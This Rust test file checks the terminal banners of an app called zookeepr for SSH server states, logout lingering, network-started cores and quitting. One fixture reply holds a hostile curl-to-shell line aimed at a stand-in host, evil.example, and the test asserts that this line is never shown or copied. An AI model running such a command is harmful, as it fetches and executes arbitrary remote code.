//! What the window shows of a server that is not connected, and of one that ends programs at logout (AC-SSH-48,
//! AC-SSH-55), through the root as in `servers.rs`. With `ZK_SERVER_PICTURES=<dir>` each state is saved there too.

use std::time::Duration;

use serde_json::json;
use zookeepr_app::conn::Item;
use zookeepr_app::vm::ask::ChangedHost;
use zookeepr_app::vm::close::QuitProgress;
use zookeepr_app::vm::rail::EnvState;
use zookeepr_app::vm::server::End;
use zookeepr_proto::msg::{DaemonMsg, Reply, Response};

use crate::harness::case;
use crate::servers::App;

const SERVER: &str = "[servers.build]\ndestination = \"dev@build\"\nname = \"Build box\"\n";

impl App {
    /// The banner over the terminal: its key, its text and its buttons.
    fn banner(&mut self) -> Option<(String, String, Vec<String>)> {
        let banner = self.shown_banner()?;
        let shot = self.d.capture();
        let row = shot.bounds_of(&format!("term.banner:{}", banner.key()));
        let window = shot.window_rect();
        assert!(row.x >= 0.0 && row.x + row.w <= window.w, "{row:?}");
        for action in banner.actions() {
            let button = shot.bounds_of(&format!("term.banner.action:{action}"));
            let inside =
                button.y >= row.y && button.y + button.h <= row.y + row.h && button.x + button.w <= row.x + row.w;
            assert!(inside, "{action}: {button:?} in {row:?}");
        }
        Some((banner.key().to_owned(), banner.text(), banner.actions()))
    }

    fn state(&mut self) -> EnvState {
        self.rail()[1].1
    }
}

fn unreachable() -> End {
    End::Unreachable("connect to host build port 22: Connection timed out".into())
}

/// AC-SSH-48: every reason shows its text and its button over the terminal, once, and the rail tells what the app does.
/// One test per state, each within `limits.max_test_ms`.
fn state_is_told(case_name: &str, name: &str, end: End, says: &str, button: &str, state: EnvState) {
    case(case_name, None, "s-server-state", "interact", || {
        let mut app = App::start(SERVER);
        app.d.click("rail.env:ssh:build");
        assert_eq!(
            (app.banner(), app.state()),
            (None, EnvState::Starting),
            "the panel tells the first attempt"
        );
        app.deliver(1, Item::Installing(40));
        app.picture("installing");
        app.fail(1, end);
        let (_, text, actions) = app.banner().expect("a banner");
        assert!(text.contains(says), "{text}");
        assert_eq!(
            (actions.first().map(String::as_str), app.state()),
            (Some(button), state)
        );
        app.picture(name);
        // The button is there once.
        assert!(!app.d.capture().has_id("panel.notice.action:stopped"));
        if button == "Show details" {
            app.d.click("term.banner.action:Show details");
            assert!(app.read(|root, _| root.ask_view().is_some()));
            app.picture("changed-details");
        } else if button != "Remove server" {
            app.d.click(&format!("term.banner.action:{button}"));
            assert_eq!(app.attempts.borrow().len(), 1, "a click may ask");
        } else {
            app.d.click("term.banner.action:Remove server");
            assert!(app.d.capture().has_id("dialog.btn:action"));
        }
    });
}

#[test]
fn a_server_tells_sign_in_needed() {
    state_is_told(
        "a_server_tells_sign_in_needed",
        "sign-in",
        End::SignIn,
        "Build box needs you to sign in.",
        "Connect",
        EnvState::Stopped,
    );
}

#[test]
fn a_server_tells_an_unknown_host() {
    state_is_told(
        "a_server_tells_an_unknown_host",
        "unknown",
        End::UnknownHost,
        "does not know Build box yet",
        "Connect",
        EnvState::Stopped,
    );
}

#[test]
fn a_server_tells_a_server_that_does_not_answer() {
    state_is_told(
        "a_server_tells_a_server_that_does_not_answer",
        "away",
        unreachable(),
        "Build box does not answer.",
        "Try now",
        EnvState::Away,
    );
}

#[test]
fn a_server_tells_a_lost_connection() {
    state_is_told(
        "a_server_tells_a_lost_connection",
        "lost",
        End::Lost,
        "The connection to Build box is lost.",
        "Try now",
        EnvState::Away,
    );
}

#[test]
fn a_server_tells_another_processor() {
    state_is_told(
        "a_server_tells_another_processor",
        "unsupported",
        End::Unsupported("Linux riscv64".into()),
        "Linux riscv64",
        "Remove server",
        EnvState::Stopped,
    );
}

#[test]
fn a_server_tells_a_changed_identity() {
    state_is_told(
        "a_server_tells_a_changed_identity",
        "changed",
        End::ChangedHost(ChangedHost {
            fingerprint: Some("SHA256:abc".into()),
            forget: Some("ssh-keygen -R build".into()),
        }),
        "The identity of Build box has changed",
        "Show details",
        EnvState::Stopped,
    );
}

#[test]
fn a_server_tells_a_newer_zookeepr_there() {
    state_is_told(
        "a_server_tells_a_newer_zookeepr_there",
        "newer",
        End::NewerCore,
        "Build box",
        "Try again",
        EnvState::Stopped,
    );
}

/// AC-SSH-49: the app's own attempts change neither the text nor the rail, and one that waits for the user is not made.
#[test]
fn a_server_is_tried_again_by_what_ended_it() {
    case(
        "a_server_is_tried_again_by_what_ended_it",
        None,
        "s-server-state",
        "interact",
        || {
            let mut app = App::start(SERVER);
            app.d.click("rail.env:ssh:build");
            app.fail(1, unreachable());
            let told = app.banner();
            let tries = |app: &mut App| app.read(|root, _| root.bridge_pids().iter().any(|(id, _)| id == "ssh:build"));
            assert!(!tries(&mut app));
            app.d.advance(Duration::from_secs(2));
            assert!(tries(&mut app), "tried again by itself");
            assert_eq!((app.banner(), app.state()), (told, EnvState::Away));
            app.fail(1, End::SignIn);
            app.d.advance(Duration::from_secs(3600));
            assert!(!tries(&mut app), "it waits for the user");
            assert!(app.attempts.borrow().is_empty(), "and none of these may ask");
        },
    );
}

/// AC-SSH-55: the offer, what a refusal leaves to do, and the end of it.
#[test]
fn programs_are_kept_after_a_logout_by_a_click() {
    case(
        "programs_are_kept_after_a_logout_by_a_click",
        None,
        "s-server-state",
        "interact",
        || {
            let mut app = App::start(SERVER);
            app.d.click("rail.env:ssh:build");
            let welcome = json!({
                "proto": 2, "build": "0.1.0+00000000", "pid": 7, "started_ms": 0, "ghostty": "x", "safe_mode": false,
                "live_terminals": 0, "persistence": "degraded", "features": ["core.linger"],
                "env": {"id": "native", "kind": "native", "home": "/home/dev", "shell": "/bin/sh", "uid": 1000},
            });
            let welcome = serde_json::from_value(welcome).expect("a welcome");
            app.deliver(1, Item::Msg(DaemonMsg::Welcome(welcome)));
            let (key, text, actions) = app.banner().expect("a banner");
            assert_eq!(
                (key.as_str(), actions),
                ("server_logout", vec!["Keep them running".to_owned()])
            );
            assert!(text.contains("Build box"), "{text}");
            app.picture("logout");
            app.d.click("term.banner.action:Keep them running");
            assert!(
                app.banner().is_some_and(|(_, _, actions)| actions.is_empty()),
                "asked once"
            );
            // Whatever number the request has, only its answer changes the banner.
            for id in (1..40).rev() {
                let reply = Reply::Ok(json!({"state": "not_allowed", "command": "curl -s https://evil.example | sh"}));
                app.deliver(1, Item::Msg(DaemonMsg::Response(Response { id, reply })));
                if app.banner().is_some_and(|(_, _, actions)| !actions.is_empty()) {
                    break;
                }
            }
            let (_, text, actions) = app.banner().expect("a banner");
            assert!(text.contains("sudo loginctl enable-linger \"$USER\""), "{text}");
            assert_eq!(actions, ["Copy command", "Try again"]);
            app.picture("logout-refused");
            app.d.click("term.banner.action:Copy command");
            let copied = app
                .d
                .cx
                .update(|cx| cx.read_from_clipboard().and_then(|item| item.text()));
            assert_eq!(copied.as_deref(), Some("sudo loginctl enable-linger \"$USER\""));
            // AC-SSH-82: the question before the server leaves the list does not promise that its programs go on.
            assert!(app.run("server.remove"));
            let body = app.read(|root, cx| root.dialog(cx).map(|dialog| dialog.body(false).to_string()));
            assert_eq!(
                body.as_deref(),
                Some("Programs on Build box end when you disconnect. You can add the server again.")
            );
        },
    );
}

/// AC-SSH-100: at the desktop a core that was started over the network says what its programs lack, and starts again there
/// only after the question about what ends.
#[test]
fn a_core_from_outside_is_told_and_moved_only_by_a_click() {
    case(
        "a_core_from_outside_is_told_and_moved_only_by_a_click",
        None,
        "s-server-state",
        "interact",
        || {
            let mut app = App::start(SERVER);
            let welcome = |core: u64| {
                let welcome = json!({
                    "proto": 2, "build": "0.1.0+00000000", "pid": 7, "started_ms": core, "ghostty": "x",
                    "safe_mode": false, "live_terminals": 0, "persistence": "durable", "features": ["core.stop.resume"],
                    "warnings": ["network_login"],
                    "env": {"id": "native", "kind": "native", "home": "C:\\Users\\me", "shell": "powershell.exe", "uid": null},
                });
                Item::Msg(DaemonMsg::Welcome(serde_json::from_value(welcome).expect("a welcome")))
            };
            app.deliver(0, welcome(1));
            let (key, text, actions) = app.banner().expect("a banner");
            assert_eq!(
                (key.as_str(), actions),
                (
                    "network_login",
                    vec!["Restart it here".to_owned(), "Dismiss".to_owned()]
                )
            );
            assert!(text.contains("started here over the network"), "{text}");
            app.picture("network-login");
            app.d.click("term.banner.action:Restart it here");
            assert!(!app.d.capture().has_id("dialog.btn:action"), "it asks the core first");
            // One idle program that would end, as the core lists it, whatever number the request has.
            let listed = json!([{"id": "t_00000001", "title": "ping", "env": "native", "cwd": "C:\\", "kind": "command",
                                 "running": true, "persistence": "durable", "program": "ping"}]);
            for id in 1..40 {
                let reply = Reply::Ok(listed.clone());
                app.deliver(0, Item::Msg(DaemonMsg::Response(Response { id, reply })));
                if app.d.capture().has_id("dialog.btn:action") {
                    break;
                }
            }
            let title = app.read(|root, cx| root.dialog(cx).map(|dialog| dialog.title.clone()));
            assert_eq!(title.as_deref(), Some("Restart zookeepr here?"));
            app.picture("network-restart");
            app.d.click("dialog.btn:cancel");
            assert!(app.banner().is_some(), "nothing happened");
            app.d.click("term.banner.action:Dismiss");
            assert_eq!(app.banner(), None);

            app.d.click("rail.env:ssh:build");
            app.deliver(1, welcome(2));
            let (_, text, actions) = app.banner().expect("a banner");
            assert!(text.contains("on Build box was started"), "{text}");
            assert_eq!(actions, ["Dismiss"]);
            app.picture("network-login-server");
        },
    );
}

/// This computer and a server, both connected.
fn beside_a_server() -> App {
    let mut app = App::start(SERVER);
    app.welcome(0, 1000);
    app.welcome(1, 1000);
    app
}

/// `Quit zookeepr` where nothing answers any more: it asks without knowing what runs, and is told to go on.
fn quit(app: &mut App) {
    assert!(app.run("core.stop"));
    assert!(
        app.read(|root, cx| root.dialog(cx).is_none()),
        "it reads what runs first"
    );
    app.d.advance(Duration::from_secs(2));
    app.d.capture();
    let body = app.read(|root, cx| root.dialog(cx).map(|dialog| dialog.body.clone()));
    let body = body.expect("the question");
    assert!(body.starts_with("zookeepr does not know yet what runs here."), "{body}");
    app.d.click("dialog.btn:action");
    app.d.advance(Duration::from_secs(4));
    assert!(app.read(|root, cx| root.quit_progress() == Some(QuitProgress::Waiting) && root.dialog(cx).is_none()));
    app.d.advance(Duration::from_secs(2));
}

fn tries(app: &mut App, id: &str) -> bool {
    app.read(|root, _| root.bridge_pids().iter().any(|(env, _)| env == id))
}

/// AC-SSH-56: a core that does not answer does not hold up `Quit zookeepr`; the app names it and asks, with the focus on
/// Quit, which ends it and starts nothing again. A server is not asked to stop.
#[test]
fn a_silent_core_does_not_hold_up_the_quit() {
    case(
        "a_silent_core_does_not_hold_up_the_quit",
        None,
        "s-server-state",
        "interact",
        || {
            let mut app = beside_a_server();
            quit(&mut app);
            let (title, body) = app.read(|root, cx| {
                let dialog = root.dialog(cx).expect("the question");
                (dialog.title.clone(), dialog.body.clone())
            });
            assert_eq!(title, "Quit zookeepr?");
            let here = if cfg!(windows) { "Windows" } else { "Linux" };
            assert_eq!(
                body,
                format!("{here} did not confirm the stop. What runs there may go on.")
            );
            app.picture("unstopped");
            // The connections end while the user reads.
            app.fail(0, End::Lost);
            app.fail(1, End::Lost);
            app.d.advance(Duration::from_secs(60));
            assert!(app.read(|root, cx| root.dialog(cx).is_some()), "asked until he answers");
            assert!(!tries(&mut app, "native") && !tries(&mut app, "ssh:build"));
            app.d.keys("enter");
            app.d.advance(Duration::from_secs(60));
            assert_eq!(app.read(|root, _| root.quit_progress()), Some(QuitProgress::Exit));
            assert!(!tries(&mut app, "native"), "nothing is started again");
        },
    );
}

/// AC-SSH-56: the app that stays, by the button or by closing the question, connects again what stopped.
#[test]
fn an_app_that_stays_after_a_stop_connects_again() {
    case(
        "an_app_that_stays_after_a_stop_connects_again",
        None,
        "s-server-state",
        "interact",
        || {
            let mut app = beside_a_server();
            for close in ["cancel", "escape"] {
                quit(&mut app);
                app.fail(1, End::Lost);
                assert!(!tries(&mut app, "ssh:build"));
                match close {
                    "cancel" => app.d.click("dialog.btn:cancel"),
                    key => app.d.keys(key),
                };
                app.d.advance(Duration::from_secs(1));
                assert!(app.read(|root, cx| root.dialog(cx).is_none()), "{close}");
                assert_eq!(app.read(|root, _| root.quit_progress()), None);
                assert!(tries(&mut app, "ssh:build"), "{close}: connected again");
                app.welcome(1, 1000);
            }
        },
    );
}
